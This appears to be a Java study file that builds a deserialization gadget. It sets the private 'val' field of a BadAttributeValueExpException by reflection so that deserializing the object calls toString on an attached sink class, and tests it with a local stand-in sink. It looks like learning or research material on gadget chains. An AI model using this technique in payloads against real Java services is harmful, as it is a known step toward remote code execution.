package com.gadget;

import javax.management.BadAttributeValueExpException;

import com.tool.ReflectTools;
import com.tool.sinkClass.ToStringClass;

import java.io.IOException;

public class BadAttr {
    public static void main(String[] args) throws IllegalAccessException, IOException, ClassNotFoundException {
        ToStringClass toStringClass = new ToStringClass();
        BadAttributeValueExpException payload = getPayload(toStringClass);
        ReflectTools.test(payload);
    }

    public static BadAttributeValueExpException getPayload(Object obj2toString) throws IllegalAccessException {
        BadAttributeValueExpException bad = new BadAttributeValueExpException("any");
        ReflectTools.setFieldValue(bad, "val", obj2toString);
        return bad;
    }
}
